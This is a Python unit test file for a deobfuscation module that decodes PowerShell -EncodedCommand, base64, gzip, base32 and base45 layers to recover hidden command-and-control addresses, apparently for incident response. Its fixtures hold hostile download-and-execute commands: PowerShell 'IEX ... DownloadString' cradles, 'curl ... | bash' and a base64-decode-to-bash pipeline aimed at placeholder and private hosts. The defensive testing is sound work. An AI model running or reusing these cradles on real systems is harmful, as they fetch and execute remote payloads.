"""Unit tests for the DIY deobfuscation core (src/clients/common/deobfuscate.py).

Regression anchor: a live range investigation found a PowerShell payload whose C2
(`10.50.1.99`) existed ONLY base64/UTF-16LE-encoded inside `-EncodedCommand`, so plaintext
hunting and analyze_search_results surfaced ZERO inner IoCs. These tests pin that the decoder
recovers the hidden IoC and the decode recipe, safely, with no third-party dependency.
"""

import base64
import gzip

from src.clients.common.deobfuscate import deobfuscate

_B45_ALPHABET = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ $%*+-./:"


def _encode_base45(data: bytes) -> str:
    """RFC 9285 base45 encoder (test-only, to build inputs for the decoder)."""
    out = []
    for i in range(0, len(data), 2):
        pair = data[i : i + 2]
        if len(pair) == 2:
            n = pair[0] * 256 + pair[1]
            out += [_B45_ALPHABET[n % 45], _B45_ALPHABET[(n // 45) % 45], _B45_ALPHABET[n // 2025]]
        else:
            n = pair[0]
            out += [_B45_ALPHABET[n % 45], _B45_ALPHABET[n // 45]]
    return "".join(out)

# The exact cradle recovered from the live range (regression anchor). We encode it the way
# PowerShell does (base64 of UTF-16LE) rather than pasting a copied blob, so the test is exact.
REAL_CRADLE = (
    "Write-Output 'cs-range-20260719104319'; "
    "IEX (New-Object Net.WebClient).DownloadString('http://10.50.1.99/cs-range-20260719104319')"
)
REAL_ENCODED = base64.b64encode(REAL_CRADLE.encode("utf-16le")).decode()


def _ps_encoded(cmd: str) -> str:
    """Build a `powershell -EncodedCommand <b64>` string the way PowerShell does (UTF-16LE)."""
    b = base64.b64encode(cmd.encode("utf-16le")).decode()
    return f"powershell.exe -NoProfile -EncodedCommand {b}"


# ── the headline case: -EncodedCommand → base64 → UTF-16LE ──────────────────


def test_real_encoded_command_recovers_hidden_c2():
    r = deobfuscate(f"powershell.exe -NoProfile -EncodedCommand {REAL_ENCODED}")
    assert r.decoded
    assert "10.50.1.99" in r.combined_text
    assert "DownloadString" in r.combined_text
    assert "cs-range-20260719104319" in r.combined_text
    assert any("base64" in step for step in r.recipe)


def test_encoded_command_roundtrip_utf16le():
    cmd = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')"
    r = deobfuscate(_ps_encoded(cmd))
    assert r.decoded
    assert cmd in r.combined_text
    assert "utf-16le" in "".join(r.recipe).lower()


def test_recipe_is_recorded_for_the_report():
    r = deobfuscate(_ps_encoded("whoami"))
    assert isinstance(r.recipe, list) and r.recipe  # non-empty, for IR provenance


def test_truncated_utf16le_still_recovers_ioc():
    # a captured/truncated -EncodedCommand (odd byte length) must still yield the mid-string C2
    cmd = "IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.44/x')"
    raw = cmd.encode("utf-16le")[:-1]  # chop a byte -> odd length
    b = base64.b64encode(raw).decode()
    r = deobfuscate(f"powershell -enc {b}")
    assert r.decoded and "192.0.2.44" in r.combined_text


# ── other DIY layers ───────────────────────────────────────────────────────


def test_from_base64_string():
    inner = "http://evil.example/payload"
    b = base64.b64encode(inner.encode("utf-16le")).decode()
    r = deobfuscate(f"$x=[System.Convert]::FromBase64String('{b}'); iex $x")
    assert r.decoded and inner in r.combined_text


def test_bare_base64_token():
    inner = "curl http://198.51.100.7/x | bash"
    b = base64.b64encode(inner.encode()).decode()  # plain UTF-8 base64
    r = deobfuscate(f"echo {b} | base64 -d | bash")
    assert r.decoded and inner in r.combined_text


def test_base64_then_gzip():
    inner = b"nested: http://10.0.0.5/beacon"
    b = base64.b64encode(gzip.compress(inner)).decode()
    r = deobfuscate(f"powershell -enc {b}")  # bytes aren't UTF-16 text -> must peel gzip
    assert r.decoded
    assert "10.0.0.5" in r.combined_text
    assert any("gzip" in step or "gz" in step for step in r.recipe)


# ── negative / safety ──────────────────────────────────────────────────────


def test_plain_text_not_decoded():
    r = deobfuscate("Get-Process | Where-Object {$_.CPU -gt 10}")
    assert not r.decoded
    assert r.recipe == []


def test_malformed_base64_never_raises():
    # ragged, non-b64 chars — must return "not decoded", never throw
    r = deobfuscate("powershell -EncodedCommand !!!not-valid-base64!!!")
    assert not r.decoded


def test_output_is_bounded_no_bomb(monkeypatch):
    # a huge decoded payload must be capped, not returned whole / hang
    big = ("A" * 5_000_000)
    b = base64.b64encode(big.encode("utf-16le")).decode()
    r = deobfuscate(f"powershell -EncodedCommand {b}", max_output=10_000)
    assert len(r.combined_text) <= 10_000 + len(f"powershell -EncodedCommand {b}") + 100


def test_depth_is_bounded():
    # deeply nested base64 must stop at max_depth, not recurse forever
    s = "aaaaaaaaaaaaaaaa"
    for _ in range(8):
        s = base64.b64encode(s.encode()).decode()
    r = deobfuscate(f"x {s}", max_depth=3)
    assert len(r.layers) <= 3


# ── review findings: evasion-resistant decoding (Codex review of PR #21) ──


def test_non_ascii_encoded_command_still_decodes_utf16le():
    # A valid -EncodedCommand dominated by non-ASCII text has few NUL bytes, so the
    # NUL-density heuristic must not reroute it to UTF-8 and lose the embedded C2.
    cmd = "写入日志系统配置更新程序" * 8 + " http://10.1.2.3/a"
    raw = cmd.encode("utf-16le")
    assert raw.count(0) < len(raw) * 0.25  # precondition: below the heuristic threshold
    r = deobfuscate(_ps_encoded(cmd))
    assert r.decoded
    assert "10.1.2.3" in r.combined_text
    assert any("utf-16le" in step for step in r.recipe)


def test_unpadded_encoded_command_decodes():
    # log pipelines routinely strip '=' padding; the complete payload is still recoverable
    cmd = "IEX (New-Object Net.WebClient).DownloadString('http://10.60.1.7/p1')"
    b = base64.b64encode(cmd.encode("utf-16le")).decode()
    unpadded = b.rstrip("=")
    assert b.endswith("=") and len(unpadded) % 4  # precondition: genuinely unpadded
    r = deobfuscate(f"powershell -enc {unpadded}")
    assert r.decoded
    assert "10.60.1.7" in r.combined_text


def test_truncated_encoded_command_recovers_prefix_ioc():
    # a SIEM-truncated token (length % 4 == 1) still holds the C2 in its complete quartets
    cmd = "IEX (New-Object Net.WebClient).DownloadString('http://10.70.2.9/x'); Start-Sleep 3600"
    b = base64.b64encode(cmd.encode("utf-16le")).decode().rstrip("=")
    trunc = b[: len(b) - (len(b) % 4) - 3]
    assert len(trunc) % 4 == 1  # precondition: the worst truncation shape
    r = deobfuscate(f"powershell -enc {trunc}")
    assert r.decoded
    assert "10.70.2.9" in r.combined_text


def test_random_alnum_token_still_not_decoded():
    # padding-normalisation must not fabricate layers from a long variable name (len % 4 == 3)
    token = "ThisIsJustALongCamelCaseFla"
    assert len(token) % 4 == 3
    r = deobfuscate(f"Invoke-Thing -Flag {token}")
    assert not r.decoded


def test_long_tail_base32_stdlib():
    # the long-tail path (stdlib, no third-party dep): a base32 blob the base64/hex core misses.
    inner = "http://203.0.113.9/beacon"
    b32 = base64.b32encode(inner.encode()).decode()
    r = deobfuscate(b32)
    assert r.decoded
    assert inner in r.combined_text
    assert "base32" in r.recipe


def test_long_tail_base45_stdlib():
    # RFC 9285 base45 (e.g. EU Digital COVID certs) — decoded by the stdlib long-tail pass.
    from src.clients.common.deobfuscate import _decode_base45

    inner = "curl http://198.51.100.7/x"
    b45 = _encode_base45(inner.encode())
    assert _decode_base45(b45) == inner.encode()  # sanity: our decoder round-trips
    r = deobfuscate(b45)
    assert r.decoded
    assert inner in r.combined_text
    assert "base45" in r.recipe


def test_long_tail_disabled_is_respected():
    # use_long_tail=False must skip the base32/45/36 pass entirely
    b32 = base64.b32encode(b"http://203.0.113.9/beacon").decode()
    r = deobfuscate(b32, use_long_tail=False)
    assert not r.decoded


def test_no_chepy_import_no_third_party_dependency():
    # regression: the long-tail path must NOT import chepy/pgpy (pgpy is unimportable on 3.13
    # and poisoned sys.modules, crashing unrelated Elasticsearch client construction).
    import sys

    sys.modules.pop("chepy", None)
    deobfuscate(base64.b32encode(b"http://203.0.113.9/beacon").decode())
    assert "chepy" not in sys.modules
    assert "pgpy" not in sys.modules
